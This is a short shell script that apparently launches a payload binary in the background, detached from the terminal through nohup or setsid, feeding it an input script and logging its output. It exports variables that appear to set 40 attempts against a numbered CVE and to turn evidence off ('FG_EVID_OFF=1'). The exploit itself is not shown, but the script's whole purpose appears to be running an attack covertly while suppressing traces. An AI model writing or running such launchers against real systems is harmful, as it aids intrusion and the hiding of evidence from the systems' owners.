# args: <payload> <script> <log>
X=$1
S=$2
L=$3
FG_EVID_OFF=1
CVE64560_ATTEMPTS=40
export FG_EVID_OFF CVE64560_ATTEMPTS
if command -v nohup >/dev/null 2>&1; then
  nohup $X --run < $S > $L 2>&1 &
elif command -v setsid >/dev/null 2>&1; then
  setsid $X --run < $S > $L 2>&1 &
else
  $X --run < $S > $L 2>&1 &
fi
echo STARTED
